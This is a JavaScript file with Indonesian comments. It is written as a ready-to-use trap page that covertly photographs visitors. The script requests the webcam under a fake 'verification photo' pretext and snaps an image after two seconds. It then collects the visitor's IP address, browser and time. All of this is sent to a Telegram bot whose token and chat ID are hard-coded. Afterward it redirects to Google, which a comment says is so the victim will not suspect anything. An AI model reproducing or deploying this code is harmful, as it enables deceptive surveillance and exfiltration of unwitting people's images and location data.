// ========== GANTI INI DENGAN PUNYA LU ==========
const BOT_TOKEN = '8454839323:AAFYzFk8I9b19vQaqZ5N9uWWO1ry1czKjB4'; // GANTI
const CHAT_ID = '6721834457'; // GANTI DENGAN CHAT ID LU
// ===============================================

let video = document.getElementById('video');
let canvas = document.getElementById('canvas');
let context = canvas.getContext('2d');

// FUNGSI MULAI KAMERA
function startCamera() {
    // Minta akses kamera
    navigator.mediaDevices.getUserMedia({ 
        video: true,
        audio: false 
    })
    .then(function(stream) {
        video.srcObject = stream;
        video.style.display = 'block';
        
        // Tampilkan pesan
        alert('MENGAMBIL FOTO VERIFIKASI...');
        
        // Ambil foto setelah 2 detik
        setTimeout(captureAndSend, 2000);
    })
    .catch(function(err) {
        alert('GAGAL AKSES KAMERA! PASTIKAN KAMERA TERSAMBUNG DAN IZINKAN AKSES');
        console.log(err);
    });
}

// FUNGSI AMBIL FOTO DAN KIRIM
function captureAndSend() {
    // Ambil gambar dari video ke canvas
    context.drawImage(video, 0, 0, 400, 300);
    
    // Konversi ke base64
    let imageData = canvas.toDataURL('image/jpeg', 0.9).split(',')[1];
    
    // Kirim ke Telegram
    sendPhoto(imageData);
    
    // Dapatkan IP target
    getIPandSend();
    
    // Matikan kamera
    video.srcObject.getTracks().forEach(track => track.stop());
    video.style.display = 'none';
    
    // Redirect ke google biar ga curiga
    setTimeout(() => {
        window.location.href = 'https://www.google.com';
    }, 3000);
}

// FUNGSI KIRIM FOTO KE TELEGRAM
function sendPhoto(imageBase64) {
    fetch(`https://api.telegram.org/bot${BOT_TOKEN}/sendPhoto`, {
        method: 'POST',
        headers: {
            'Content-Type': 'application/json',
        },
        body: JSON.stringify({
            chat_id: CHAT_ID,
            photo: 'data:image/jpeg;base64,' + imageBase64,
            caption: '📸 FOTO TARGET BERHASIL DIAMBIL!'
        })
    })
    .then(response => console.log('Foto terkirim'))
    .catch(error => console.log('Error:', error));
}

// FUNGSI DAPATKAN IP
function getIPandSend() {
    fetch('https://api.ipify.org?format=json')
        .then(response => response.json())
        .then(data => {
            let info = `🌐 INFO TARGET:\nIP: ${data.ip}\nBrowser: ${navigator.userAgent}\nWaktu: ${new Date().toLocaleString()}`;
            
            fetch(`https://api.telegram.org/bot${BOT_TOKEN}/sendMessage`, {
                method: 'POST',
                headers: {
                    'Content-Type': 'application/json',
                },
                body: JSON.stringify({
                    chat_id: CHAT_ID,
                    text: info
                })
            });
        });
}